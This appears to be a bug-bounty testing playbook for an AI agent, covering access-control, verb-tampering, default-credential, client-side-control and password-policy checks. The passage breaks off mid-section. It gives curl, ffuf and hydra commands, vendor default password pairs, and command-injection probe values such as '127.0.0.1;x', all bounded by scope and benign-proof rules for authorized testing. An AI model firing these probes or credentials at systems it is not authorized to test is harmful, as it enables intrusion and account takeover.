# Supplementary playbooks — topics with no card

> Part of skill `bb-hunt-methodology` (2026-12-15). Topics the 3bdo-fathi archive teaches that have **no technique card** (the card
> set is pinned 1:1 to the 280 HackTricks raw pages). Each playbook: *Fire when you see · Why it matters · Test steps · Oracle ·
> Floor · Bypasses · Related · Sources*. Written from the distilled notes, then adversarially reviewed for the Floor, accuracy and
> links; anything unconfirmed is marked `(verify)`. Routed from `methodology/TRIGGERS.md § Supplementary playbooks`. Leads for
> hypotheses, never evidence; the Floor (`SYSTEM-PROMPT.md §1`) outranks every step.

## Index


**Access control & authentication (no-card topics)**

- [Broken function-level authorization, role-matrix testing & forced browsing](#bfla-role-matrix-forced-browsing)
- [HTTP verb tampering](#http-verb-tampering)
- [Default credentials](#default-credentials)
- [Client-side-only controls](#client-side-only-controls)
- [Weak password policy & guessable recovery](#weak-password-policy-guessable-recovery)
- [Session-management lifecycle](#session-management-lifecycle)
- [Fail-open authorization & error-handling probing](#fail-open-error-handling)

**Information disclosure & recon (no-card topics)**

- [Generic information disclosure](#generic-information-disclosure)
- [Search-engine dorking & web archives](#search-engine-dorking-web-archives)
- [Document metadata & redaction leaks](#document-metadata-redaction-leaks)
- [DNS record intelligence](#dns-record-intelligence)
- [Location / distance oracle](#location-distance-oracle)
- [Cloud storage bucket ACLs](#cloud-storage-bucket-acls)
- [Browser storage review](#browser-storage-review)
- [Weak TLS & cleartext transport](#weak-tls-cleartext-transport)
- [Screenshot triage at scale](#screenshot-triage-at-scale)

**CI/CD, common admin apps, thick clients & process**

- [CI/CD poisoned pipeline execution (GitHub Actions, GitLab CI, Jenkinsfile, Azure Pipelines)](#cicd-poisoned-pipeline-execution)
- [Exposed CI/CD consoles (Jenkins, GitLab, Azure DevOps, Drone, TeamCity, ArgoCD)](#exposed-cicd-consoles)
- [Common admin applications: Jenkins, GitLab, Splunk, PRTG, osTicket, WebLogic, Nagios XI (+ Tomcat CGI, ColdFusion, IIS tilde pointers)](#common-admin-applications)
- [Thick-client analysis (Java jar, .NET assemblies, Electron) → the web surface it reveals](#thick-client-analysis)
- [Program selection & engagement intake (→ scope.md)](#program-selection-engagement-intake)
- [Legacy & low-priority coverage rows: INPV-13 format string, CLNT-08/CONF-08 Flash & RIA policy, CONF-09 file permissions, INPV-16 incoming-request monitoring](#legacy-low-priority-coverage)

**Mobile / Android**

- [Android app surface harvest](#android-app-surface-harvest)
- [Android component / IPC attacks](#android-component-ipc-attacks)
- [Deeplink → WebView](#android-deeplink-webview)
- [TLS interception & pinning bypass](#android-tls-interception-pinning-bypass)
- [Frida & objection instrumentation](#frida-objection-instrumentation)
- [Mobile local data exposure](#mobile-local-data-exposure)
- [Client-integrity / attestation trust](#client-integrity-attestation-trust)
- [Native-app OAuth](#native-app-oauth)

---

# Access control & authentication (no-card topics)

> Supplementary playbooks for topics that have no technique card. Each one adds only what the linked cards don't already cover. Every request below is *staged* for the operator to fire. Capture follows Floor §1.7 (Chrome network log → HAR in `evidence/`; CLI output saved raw). `A` = attacker account and `B` = victim account; both belong to the operator. `<A_COOKIE>`/`<B_COOKIE>`/`<ADMIN_COOKIE>` are placeholders for cookies from controlled sessions.

---

<a id="bfla-role-matrix-forced-browsing"></a>
## Broken function-level authorization, role-matrix testing & forced browsing
**Fire when you see:** more than one role or plan tier (admin/staff/support/member/viewer, free/pro, org owner vs. member), `/admin`, `/manage`, `/internal`, `/staff`, `/backoffice`, `/api/admin/*`, `/api/internal/*`, or `/api/v0|v1|v2/*` side by side, a Swagger/OpenAPI group named `Roles`/`Admin`/`Users`/`Customers`, GraphQL mutations like `createUser`/`setRole`/`deleteOrg`, JS role gates (`isAdmin`, `user.role ===`, `hasPermission(`, `can[A-Z]\w+`) that only hide menu items, an invite/member-management screen with a role dropdown, collection endpoints (`/customers`, `/billing-addresses`, `/users`) next to `/me`-style endpoints, a mobile or partner API host, and `Server: Kestrel` or another framework banner that points at `/swagger`.

**Why it matters / ceiling:** a low-privilege account calls a function reserved for a higher role, such as reading every tenant's records, creating or promoting users, or changing org config. The top rung is a demonstrated admin-only write (for example, a controlled member promotes itself to owner). Do not climb to impersonating or destroying real tenants.

**Test steps:**
1. **P0 precondition:** you hold at least two roles that are both controlled: `ADMIN` (owner of a tenant you created) and `LOW` (member, viewer, or free tier in the same tenant), plus a logged-out client. If you only have one role, run only steps 4–6 (forced browsing and drift as LOW or logged-out). → If no role boundary exists, stop.
2. **Build the role × function matrix** before firing anything. Rows are functions, taken from the ADMIN HAR, the Swagger spec, GraphQL mutations, and JS routes. Columns are anon, LOW, and ADMIN, with the expected allow/deny in each cell. Mine JS for routes the UI never shows LOW: `grep -hoE '"/(api/)?(admin|internal|staff|manage|v[0-9]+)/[A-Za-z0-9_/{}:-]+"' recon/*/js/*.js | sort -u`. Persist the matrix in the coverage model. It is the oracle for every later step.
3. **Autorize-style replay without a proxy.** As ADMIN, click through every admin function in Chrome and save `admin.har`. Extract the requests: `jq -r '.log.entries[].request | "\(.method) \(.url)"' admin.har | sort -u > admin-fns.txt`. First drop GETs that have side effects (logout, delete, approve, toggle, export, `?action=`/`?do=` handlers) and any URL carrying ADMIN's own token in the query string: `grep -E '^(GET|HEAD) ' admin-fns.txt | grep -viE 'logout|signout|delete|remove|approve|toggle|export|purge|[?&](action|do|cmd)=' > admin-reads.txt`, then review the list by eye. Stage a replay of each remaining **read-only** entry with the LOW cookie and with no cookie, changing nothing else, saving every body raw: `mkdir -p evidence/bfla; n=0; while read m u; do for c in "<LOW_COOKIE>" ""; do n=$((n+1)); printf '%s %s %s [%s] ' "$n" "$m" "$u" "${c:+low}"; curl -sk -X "$m" ${c:+-H "Cookie: $c"} -o "evidence/bfla/r$n.body" -w '%{http_code} %{size_download}\n' "$u"; sleep 1; done; done < admin-reads.txt | tee evidence/bfla/replay.txt`. Expect: the status and size match the ADMIN baseline, so the function is unprotected. A 401/403 or a login page means it is enforced. → For hits, go to step 7. For state-changing entries (POST/PUT/PATCH/DELETE), stage them one at a time in step 8, never in a loop.
4. **Forced browsing of unlinked admin routes** as LOW, then logged-out, rate-capped: `ffuf -u https://<host>/FUZZ -H 'Cookie: <LOW_COOKIE>' -w /usr/share/seclists/Discovery/Web-Content/AdminPanels.txt -mc 200,204,301,302,401,403 -rate 10 -o fb-low.json`. The wordlist name comes from the source post (verify it exists in your SecLists checkout; otherwise use a short admin-path list). Also request each JS-derived route from step 2 directly. Expect: a 200 with admin content. A 302 whose body is still large is an execution-after-redirect lead (the body holds the page). → step 7.
5. **Version, prefix, and channel drift.** Send the same admin operation with the LOW token across every sibling: `for v in v0 v1 v2 v3 internal legacy beta; do curl -sk -H 'Authorization: Bearer <LOW_TOKEN>' -o /dev/null -w "$v %{http_code} %{size_download}\n" https://<host>/api/$v/admin/users; done`. Repeat against the mobile or partner host and against the GraphQL twin of the REST call. Expect: an older or parallel route returns data that the current route denies. → step 7.
6. **Collection vs. `/me` twins.** Where LOW has `/api/v1/customers/me/billing-address`, call the collection `/api/v1/customers/billing-addresses` or `/api/v1/customers` with LOW. Expect: other customers' rows come back, which is a BFLA rather than an IDOR because no ID was swapped. Seed controlled B's billing address first so the proof row can be B's. → Record **one** row (B's if present, otherwise one third-party row, redacted), and stop.
7. **Provisioning and role-assignment escalation (IDNT-03).** As LOW, replay ADMIN's invite or create-user request with `"role":"admin"`/`"owner"`, the role-change request targeting LOW itself, and the remove-member request targeting a controlled throwaway member that you can re-invite (never ADMIN, never the tenant owner). Also check whether a mid role (manager) can grant a role above its own. Fire each once. Expect: a 2xx and the role or membership actually changes, which you verify by re-reading as ADMIN. → Revert at once as ADMIN (demote LOW, re-invite or delete the throwaway you created).
8. **Write rung (single, reversible).** Pick the most benign admin-only mutation on the operator's own tenant, such as renaming a test object or toggling a non-security setting and toggling it back. Fire it once with LOW. Expect: a 2xx, plus an independent ADMIN read showing the change. → Revert, stop, and hand off for validation.

**Oracle:** the validator replays one admin-only request with only the session cookie swapped from ADMIN to LOW. It observes the same status and the same body (hash or key fields) as the ADMIN baseline, or, for writes, the state change confirmed by a separate ADMIN read. **Negative controls:** the same request with no cookie gets 401 or a login redirect, and LOW on a function known to be guarded gets 403. Together they show the LOW session is genuinely low-privilege and not mis-scoped.

**Floor:** benign proof = one admin-only read by LOW that matches the ADMIN baseline, or one reversible write on the operator's own tenant confirmed by an ADMIN read and then reverted. Never loop state-changing verbs. Irreversible admin functions (delete org/tenant, purge, data wipe, billing or plan changes, bulk export of real data) are **not fired**: prove the gap with the read, create, or reversible-toggle rung on the same controller instead. Deleting a throwaway user or object that you created in your own tenant is allowed once, as cleanup-shaped proof. Collection endpoints: one redacted row (prefer controlled B's), no pagination walk. Never act on another real tenant. The `ffuf`/kiterunner passes are operator-launched recon at `-rate` ≤ 10 and produce leads, not findings. No intercepting proxy (Floor §1.7), so Burp Autorize is out; the method is HAR + curl replay, fired by the operator.

**Bypasses / variants:**
- Check present on GET but missing on PUT/PATCH/POST/DELETE of the same route (see the verb-tampering playbook below), or authorization implemented as a decorator on one verb only.
- The UI hides a button while the API is open. A JS route map gated by `if (isAdmin) menu.add(...)` lists exactly what to request.
- Role taken from a client value: cookie `role=employee`→`admin` (the needed role name often leaks in an error such as "...for admins only"), a hidden field, or a JWT `role` claim. See the mass-assignment and JWT cards.
- Header trust: `X-Original-URL: /admin`, `X-Forwarded-For: 127.0.0.1`. Static exports (`/exports/*.csv`, `/reports/*.pdf`) served by the web tier with no app authorization check.
- GraphQL: authorization enforced per query but not per mutation or per field. Batched operations borrow the first operation's authorization.
- Self-approval / maker-checker: LOW approves its own pending request.

**Related:** [403-and-401-bypasses](../../../methodology/cards/vuln/403-and-401-bypasses.md) · [idor](../../../methodology/cards/vuln/idor.md) · [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [mass-assignment-cwe-915](../../../methodology/cards/vuln/mass-assignment-cwe-915.md) · [graphql](../../../methodology/cards/vuln/graphql.md) · [hacking-jwt-json-web-tokens](../../../methodology/cards/vuln/hacking-jwt-json-web-tokens.md) · [swagger-openapi-ui](../../../methodology/cards/tech/swagger-openapi-ui.md) · [debug-and-admin-endpoints](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [business-logic-vulnerabilities](../../../methodology/cards/vuln/business-logic-vulnerabilities.md) · [special-http-headers](../../../methodology/cards/vuln/special-http-headers.md) · skills `idor`, `api-misconfig`, `auth-bypass`, `web-fuzzing`, `graphql`, `business-logic`

**Sources:** https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-17-application-logic-errors-and-broken-access-control/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-24-api-hacking/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-10-insecure-direct-object-references-idor/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-4-identity-management/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-6-authorization/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/htb-academy-part-23-api-attacks/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/

---

<a id="http-verb-tampering"></a>
## HTTP verb tampering
**Fire when you see:** a `WWW-Authenticate: Basic realm=...` 401 on GET to an admin, staging, or action path, a 403/405 that differs by method, `Allow:` from OPTIONS that disagrees with what actually works, a filter message on GET ("Malicious request denied!", "Invalid characters") for a value the handler uses, PHP (`X-Powered-By: PHP`, `.php` routes, `$_REQUEST`-style apps), Java EE `web.xml` `<security-constraint>` with `<http-method>` entries, Apache `<Limit GET POST>`, Spring `antMatchers(HttpMethod.GET, ...)` in leaked source, a Rails/Laravel/Symfony stack (`_method` override), an `X-HTTP-Method-Override` mention in JS or docs, or CSRF tokens checked only on POST.

**Why it matters / ceiling:** when an authentication, authorization, CSRF, or input filter applies to only some verbs, an unauthenticated or low-privilege caller can run the guarded action or slip a payload past the filter into a sink. The ceiling is whatever the guarded action or the downstream sink allows. A verb delta alone is only an indicator.

**Test steps:**
1. **P0 precondition:** confirm a real method-scoped gate. Either a GET returns 401/403 or a filter rejection, or a state change is CSRF-protected on POST. Identify the action's side effect **before** firing: only proceed against read-only actions or actions that are reversible on the operator's own data. → If the side effect is destructive, prove it only with a no-op/HEAD variant, or note the lead and stop.
2. **Baseline:** `curl -sk -i https://<host>/<path>` records status, `WWW-Authenticate`, `Allow`, and body length. `curl -sk -i -X OPTIONS https://<host>/<path>` records `Allow`, but OPTIONS can lie, so test each verb.
3. **Safe verb sweep (no body, no destructive verbs):** `for m in GET HEAD OPTIONS POST FOO get; do curl -sk -X $m -o /dev/null -w "$m %{http_code} %{size_download}\n" https://<host>/<path>; done`. Expect: a 200, a HEAD with `Content-Length` > 0, or a blank 200 plus the action's side effect where GET was 401/403. That means the gate is scoped to listed verbs (Apache `<Limit>`, Java EE `<http-method>`). → step 6. Add PUT/PATCH/DELETE only for a reversible action on your own object, one at a time.
4. **Override channels** (route as the guarded verb while sending an allowed one): `curl -sk -X POST -H 'X-HTTP-Method-Override: PUT' ...`, then the same with `X-HTTP-Method:` and `X-Method-Override:`, then body `_method=PUT` (Rails/Laravel/Symfony form override), then query `?_method=PUT` where method-override middleware reads the query. Aim these only at a route whose guarded verb acts on your own reversible object, one request each. Expect: the response differs from plain POST, which means the override is honoured. Next, check whether the authorization or WAF rule evaluated the outer verb.
5. **Filter bypass (GET-only filter vs. `$_REQUEST`).** Send the filter-tripping value as GET → blocked. Then convert to POST and **move the parameters into the body** (`Content-Type: application/x-www-form-urlencoded`). Changing only the verb fails. Use a benign trip value such as `filename=test;x` and not a live payload. Expect: "File added" or acceptance where GET was refused. → Route to the sink card (command injection, SQLi, XSS) and prove with its benign rung (`id`, a unique OOB token, a DOM marker).
6. **Reverse direction (CSRF / authorization on POST only).** Replay the protected POST as GET with the same params in the query string, dropping the CSRF token, against your own account. Alternatively replay a POST that checks `uid`+token as GET with B's `uid` (controlled B only). Expect: the state change is applied. → Pair with the CSRF card for the cross-site rung.
7. **HEAD-as-GET framework quirk.** Rails/Express/Flask route HEAD to the GET handler. Code branching on `request.get?`/`method == 'GET'` can push HEAD into the "else" (POST) branch without a CSRF check, so try HEAD on GET routes that have side effects (for example an OAuth authorize/approve endpoint). Fire it once, on your own account, against a benign and reversible side effect only (for example authorizing an OAuth app you registered yourself, then revoking it). Expect: the side effect happens with no body returned.

**Oracle:** the validator sends the baseline (GET → 401/403/filter message), then the single-variable change (method or override channel only, with params relocated only for the filter case), and observes protected content or a side effect that an independent read confirms. **Negative controls:** the baseline GET repeated afterwards is still denied (the gate is live, not flaky), and the tampered verb against a path known to enforce method-independent authorization is denied.

**Floor:** do not reproduce a lab-style tampered reset or delete against a real endpoint, because the source lab's OPTIONS-triggered reset wiped files. Never sweep DELETE/PUT across endpoints. Fire state-changing verbs only on your own reversible objects, and use B (controlled) for any cross-user write. For the filter case, the proof is the filter skipped plus the sink's benign rung, never a shell. Report TRACE echoing cookies as hardening only.

**Bypasses / variants:**
- Nonsense or lowercase verbs (`FOO`, `get`, `JEFF`) that the server maps to GET while the ACL matches exact strings. Some servers also answer `HTTP/1.0` without `Host` differently.
- JSON ↔ form ↔ multipart content-type swap so that a different parser (and filter) handles the body.
- Parameter location swap for `$_REQUEST`: GET↔POST, and a cookie only where cookies reach `$_REQUEST`. The shipped `php.ini-production`/`-development` set `request_order = "GP"` (no cookies). With `request_order` unset, PHP falls back to `variables_order` (`EGPCS`), which includes `C`.
- Odd-verb responses (TRACE/TRACK) leaking a proxy-added trust header (`X-Custom-IP-Authorization`), which you then replay on the original request (see the 403 card).
- WebDAV verbs (`PROPFIND`, `MOVE`, `COPY`) on IIS/Apache. See the PUT/WebDAV card for write tests.
- Proxy vs. backend: an edge ACL on `GET /admin` while the backend serves `POST /admin`. Also check `X-Original-URL` together with a tampered verb.

**Related:** [403-and-401-bypasses](../../../methodology/cards/vuln/403-and-401-bypasses.md) · [put-method-webdav](../../../methodology/cards/tech/put-method-webdav.md) · [csrf-cross-site-request-forgery](../../../methodology/cards/vuln/csrf-cross-site-request-forgery.md) · [command-injection](../../../methodology/cards/vuln/command-injection.md) · [parameter-pollution](../../../methodology/cards/vuln/parameter-pollution.md) · [proxy-waf-protections-bypass](../../../methodology/cards/vuln/proxy-waf-protections-bypass.md) · [special-http-headers](../../../methodology/cards/vuln/special-http-headers.md) · [php-tricks-esp](../../../methodology/cards/tech/php-tricks-esp.md) · [apache](../../../methodology/cards/tech/apache.md) · skills `api-misconfig`, `auth-bypass`, `csrf`, `waf-bypass`, `web-fuzzing`

**Sources:** https://3bdo-fathi.github.io/posts/htb-academy-part-30-web-attacks/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-8-input-validation/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-17-application-logic-errors-and-broken-access-control/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-10-insecure-direct-object-references-idor/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/

---

<a id="default-credentials"></a>
## Default credentials
**Fire when you see:** a Basic-auth 401 with a vendor realm (`realm="Tomcat Manager Application"`, `realm="NETGEAR"`), product login pages on in-scope hosts (`/manager/html`, `/jmx-console/`, `/phpmyadmin/`, `/grafana/login`, Jenkins `/login`, Zabbix, Kibana, RabbitMQ `:15672`, router/camera/printer/NAS web UIs, VPN/appliance portals), `staging.`/`dev.`/`uat.` hosts carrying a product banner, a favicon hash or `<title>` naming an off-the-shelf product, an unfinished setup wizard (`/install`, `/setup`), seeded or demo accounts mentioned in docs, or "default password" in a vendor manual for the fingerprinted version.

**Why it matters / ceiling:** one documented pair turns into an authenticated admin session on the product. Its ceiling is the product's admin capability, but under the floor the demonstrated ceiling is **login success only**. Describe the reachable capability (for example "Tomcat manager allows WAR deploy") from the vendor docs and do not exercise it.

**Test steps:**
1. **P0 precondition (gate before any login attempt).** The product host is in scope, and the program explicitly allows default-credential checks (it does not forbid credential guessing). The **operator** writes that approval into `scope.md` before the run; the agent never writes, widens, or infers it. G-Tripwire treats "a credential the target did not issue in this run" as void unless that exception is recorded. → If there's no approval, record the lead as `unreached` and stop.
2. **Fingerprint the exact product and version:** `curl -sk -i https://<host>/` gives `Server`, `WWW-Authenticate`, `<title>`, and asset paths. `curl -sk https://<host>/favicon.ico | python3 -c 'import sys,mmh3,base64;print(mmh3.hash(base64.encodebytes(sys.stdin.buffer.read())))'` gives the favicon hash. The version decides which defaults apply, since many products force a change or randomise defaults per install.
3. **Shortlist at most five pairs for that product.** Sources: the vendor manual, SecLists `Passwords/Default-Credentials/default-passwords.csv` filtered by product (`grep -i 'tomcat' default-passwords.csv`; the first column is the vendor, so do not anchor on the product name), `tomcat-betterdefaultpasslist.txt`, and the service-specific `*-betterdefaultpasslist.txt` files (the source uses `ftp-betterdefaultpasslist.txt` with `hydra -C`; pick the one matching the service; an `http-`/`tomcat-` variant may not exist in your checkout (verify)). Examples: `tomcat:tomcat` or `admin:admin` (Tomcat ships no manager user by default; these pairs come from installers, distro packages and tutorials), `admin:admin` (Grafana), `admin:<blank>`, `root:<blank>` (phpMyAdmin over a default MySQL), `guest:guest` (RabbitMQ; since 3.3.0 `guest` may log in only from localhost, so a remote success means the operator re-enabled it). Never use generic password lists.
4. **Baseline a known-wrong pair and the lockout policy.** `curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -u 'bbwrong:bbwrong' https://<host>/manager/html` gives the failure marker (401 Basic, or the form's error string or redirect). Check the docs for an account-lockout threshold, and keep total attempts well under it.
5. **Fire the shortlist one pair per request and stop on the first success.** Basic: `curl -sk -o /dev/null -w '%{http_code}\n' -u 'tomcat:tomcat' https://<host>/manager/html`. Form: `curl -sk -i -c jar -d 'username=admin&password=admin' https://<host>/login | grep -iE '^(HTTP|Location|Set-Cookie)'`. The `hydra -C <pairs.txt> -f -t 1 -s <port> <host> http-get /<path>` form (`-C` takes `user:pass` lines; use `https-get`, or add `-S`, for TLS) is acceptable only with the ≤5-pair shortlist; never pass `-L`/`-P` lists. Expect: 200 instead of 401, or a session cookie with a 302 to the dashboard. → step 6.
6. **Capture the proof and leave.** Save the login response and **one** screenshot of the landing page header showing the authenticated product UI with no data panels. Then log out at once. Do not browse, open config, view users, or change the password. If the product forces a "change default password" screen (Grafana), that screen is the proof: neither submit it nor click "Skip".
7. **Sibling sweep, bounded.** Repeat steps 2–6 only on other in-scope hosts with the same fingerprint (`staging`/`dev` clones). Also check the cousin issue: an open setup wizard. Report it from the GET of the wizard page and never complete the wizard, which would take ownership.

**Oracle:** the validator, under the same recorded operator exception, sends one request with the default pair and observes the success marker (authenticated status/cookie/redirect). **Negative control:** the same request with a wrong password shows the failure marker, which shows the pair, not the endpoint, made the difference.

**Floor:** benign proof = the authenticated response or landing-page header for one default pair, then immediate logout. This is a credential-use test, so it needs recorded operator and program approval first. Use the vendor-documented shortlist only. No spraying, no rockyou, no username lists, and never against real-user login pages (accounts on the main app belong to real people; test default-credential *patterns* there only on accounts you provisioned, such as an issued temp password `Welcome1`). One success is enough. Do not change settings, deploy, read data, or reuse the session. Credentials found hardcoded in JS/APK/repos are *found secrets*: report them and never try them.

**Bypasses / variants:**
- Layered staging auth: a Basic gate with defaults in front of an inner admin form. Treat the inner form as a separate P0 and baseline it separately.
- Predictable initial passwords from provisioning or invites (`Welcome1`, `Changeme123`, username, `<Company>2024!`). Provision several of your own accounts and look for the pattern.
- Default API keys or tokens in product docs (`X-API-Key: changeme`), default SNMP/JMX/management ports. These are credential use too: same recorded operator exception, one read-only request, in-scope web surfaces only.
- Blank password, or username equal to password, on DB admin consoles. Vendor support or backdoor accounts named in advisories (CVE-listed): match the version first.

**Related:** [login-bypass](../../../methodology/cards/vuln/login-bypass.md) · [tomcat](../../../methodology/cards/tech/tomcat.md) · [jboss](../../../methodology/cards/tech/jboss.md) · [grafana](../../../methodology/cards/tech/grafana.md) · [zabbix](../../../methodology/cards/tech/zabbix.md) · [joomla](../../../methodology/cards/tech/joomla.md) · [debug-and-admin-endpoints](../../../methodology/cards/tech/debug-and-admin-endpoints.md) · [rate-limit-bypass](../../../methodology/cards/vuln/rate-limit-bypass.md) · [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md) · skills `tech-infra-appliances`, `enterprise-vpn-attack`, `tech-java-jvm`, `tech-cms-apps`, `auth-bypass`

**Sources:** https://3bdo-fathi.github.io/posts/htb-academy-part-6-login-brute-forcing/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-5-authentication/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/

---

<a id="client-side-only-controls"></a>
## Client-side-only controls
**Fire when you see:** `pattern="..."`, `maxlength=`, `min=`/`max=`/`step=`, `type="number|email|url|date"`, `required`, `disabled`, `readonly`, `<input type="hidden" name="price|role|plan|user_id|approved">`, `<select>` with a short option set, `accept="image/*"` on file inputs, `onsubmit=`/`onchange=` validators, browser messages such as "Please match the requested format." that appear **without any request in the network log**, form schemas in bundles (`yup.`, `zod.`, `Joi.`, `validate:`), greyed or locked paid features (`isPremium`, `plan === 'pro'`, `featureFlags`, `canExport`), and a response-driven UI gate (`{"allowed":false}` / `"upgrade_required"` read by JS).

**Why it matters / ceiling:** the server trusts that the browser already enforced the rule. The bypass by itself is informational. The ceiling is whatever the unchecked value reaches: an injection sink (command injection behind an IP-pattern field), price or quantity logic, an unrestricted file type, a role or ownership field, or a paid feature used from a free account.

**Test steps:**
1. **P0 precondition:** find a control enforced only in the browser. Submit an out-of-rule value through the UI and watch Chrome's network log. If the UI blocks it and **no request is sent**, the check is client-side. Collect every control from saved pages and bundles: `grep -oE '(pattern|maxlength|minlength|min|max|step|accept)="[^"]*"' recon/*/pages/*.html | sort -u` · `grep -nE 'type="hidden"|disabled|readonly' recon/*/pages/*.html` · `grep -ohE '\b(is_?[Pp]remium|plan|tier|canExport|feature[A-Z]\w*|upgrade_required)\b' recon/*/js/*.js | sort | uniq -c`. → If the server already echoes the same validation errors (a request is sent and rejected), the control isn't client-only. Stop.
2. **Baseline:** submit a **valid** value through the UI and save the raw request from the HAR. This is the template, and its response shape is the reference.
3. **Single-variable violation.** Replay the template with exactly one rule broken: an out-of-pattern character, a length above `maxlength`, a negative/decimal/huge value for `type=number`, an out-of-range value outside `min`/`max`, an omitted `required` field, a `<select>` value not in the list, a re-enabled `disabled` field, or a hidden field changed (`price=62.50`→`1.00`, `role=user`→`admin`). Example: `curl -sk -H 'Cookie: <A_COOKIE>' --data-urlencode 'ip=127.0.0.1;x' https://<host>/ping`. Expect: 2xx with no validation error. → step 4.
4. **Read-back:** fetch the object or page independently to confirm the value **persisted or was processed** by the server, not merely echoed. Expect: the stored or acted-on value equals your out-of-rule input. → step 5.
5. **Route to the sink and climb its benign rung.** Shell-ish field → command-injection card (`127.0.0.1%0aid` or a unique OOB token). Price/qty/discount → business-logic or payment card, and stop at the server-computed total before payment. File `accept=` → file-upload card, with a harmless marker file. Hidden role/owner → mass-assignment or IDOR card. Length → stored-XSS or truncation collision (for example, a username cut to `maxlength` colliding with B). Expect: the sink-specific signal.
6. **Paid or locked features.** Find the API call behind the greyed button in the bundle (search near the feature-flag string for `fetch(`/`axios.` and a path). Call it with the free-tier account A: `curl -sk -X POST -H 'Cookie: <A_FREE_COOKIE>' -H 'Content-Type: application/json' -d '{...}' https://<host>/api/<feature>`. Expect: 2xx and the resource is created or exported. → Use it once, then delete what was created.
7. **Response-side gates.** If the UI decides from a response flag (`"allowed":false`, `"is_admin":false`), flip it in the response (DevTools local override) **only to learn which follow-up request fires**. Then send that follow-up raw. Expect: the follow-up succeeds server-side. A flipped UI alone is not a finding. Also read the body of protected 302s, because execution-after-redirect means the content was sent anyway.

**Oracle:** the validator replays the raw request with the single out-of-rule value and sees a 2xx, then an independent read shows the value stored or acted on (or the paid resource exists). **Negative controls:** the same value entered through the UI is blocked with no request sent (screenshot plus empty network log), and a field the server *does* validate rejects a malformed value server-side. This shows the gap is specific to this field.

**Floor:** the proof value must be benign: a sink marker, `id`, a DOM marker or `console.log` for XSS, never `alert` and never a shell. Price tampering stops at the server-calculated total, with no real payment, order fulfilment, or refund. Paid features: one minimal use on your own account, then remove the artefact. Do not consume metered resources (SMS, compute, credits) beyond a single call. On-path tampering of other users' traffic is out of scope: tamper only your own requests.

**Bypasses / variants:**
- Front-end framework validation (React Hook Form/yup/zod) mirrored in the API request: send the raw JSON with extra keys or types (`"qty":-1`, `"qty":"1e9"`, `"qty":[1]`).
- Upload: delete the JS `if` check, or upload a real image and swap `filename=` and body at the wire. MIME is client-set.
- Mobile client enforces the rule and the API does not. Replay the mobile request shape with violating values.
- Disabled-button pattern: the button is disabled until a condition holds, but the endpoint accepts the call immediately (for example "submit before KYC", "vote twice").
- Client-computed values the server trusts: totals, `NetSum`, signatures computed in JS (see the web-api signature section), and step counters in multi-step wizards.

**Related:** [business-logic-vulnerabilities](../../../methodology/cards/vuln/business-logic-vulnerabilities.md) · [bypass-payment-process](../../../methodology/cards/vuln/bypass-payment-process.md) · [mass-assignment-cwe-915](../../../methodology/cards/vuln/mass-assignment-cwe-915.md) · [file-upload](../../../methodology/cards/vuln/file-upload.md) · [command-injection](../../../methodology/cards/vuln/command-injection.md) · [login-bypass](../../../methodology/cards/vuln/login-bypass.md) · [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [debugging-client-side-js](../../../methodology/cards/tool/debugging-client-side-js.md) · [integer-overflow](../../../methodology/cards/vuln/integer-overflow.md) · skills `business-logic`, `file-upload`, `command-injection`, `api-misconfig`

**Sources:** https://3bdo-fathi.github.io/posts/htb-academy-part-8-command-injections/ · https://3bdo-fathi.github.io/posts/htb-academy-part-14-using-web-proxies/ · https://3bdo-fathi.github.io/posts/htb-academy-part-29-file-upload-attacks/ · https://3bdo-fathi.github.io/posts/htb-academy-part-7-broken-authentication/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-11-business-logic/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-17-application-logic-errors-and-broken-access-control/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/

---

<a id="weak-password-policy-guessable-recovery"></a>
## Weak password policy & guessable recovery
**Fire when you see:** a password-rules hint at signup ("min 6 characters"), a strength meter in JS (`zxcvbn`, `minLength:`, a password regex in the bundle), a registration that accepts short or common passwords, "security question" recovery (`favourite colour`, `city of birth`, `first pet`, `securityQuestion` in API JSON), user-written questions, a short numeric or obviously structured reset token in a URL (`?token=4821`, `?code=`, hex/base64 tokens with visible timestamps), separate signup / change / reset / admin-create / API password endpoints, and `SupplierDidNotProvideYet`-style placeholders in listing JSON.

**Why it matters / ceiling:** these flaws make account guessing or recovery takeover feasible. The honest ceiling is a **computed** exposure (keyspace ÷ allowed attempts) demonstrated on the operator's own account, or, at most, predicting your own next reset token. Many programs list weak-policy-alone as out of scope, so pair it with a missing rate limit or a guessable recovery to matter.

**Test steps:**
1. **P0 precondition:** you can create your own accounts (fresh mailboxes, via `tools/mailtm.py`) and run signup, change, and reset on them. The program does not exclude password-policy reports (if it does, keep only steps 5–6). → If there are no self-service accounts, stop.
2. **Read the stated policy** from the UI text, the JS validator, and the API error on a deliberately bad signup. Record min/max length, classes, and blocklist hints. A policy the server never re-checks belongs to the client-side-controls playbook.
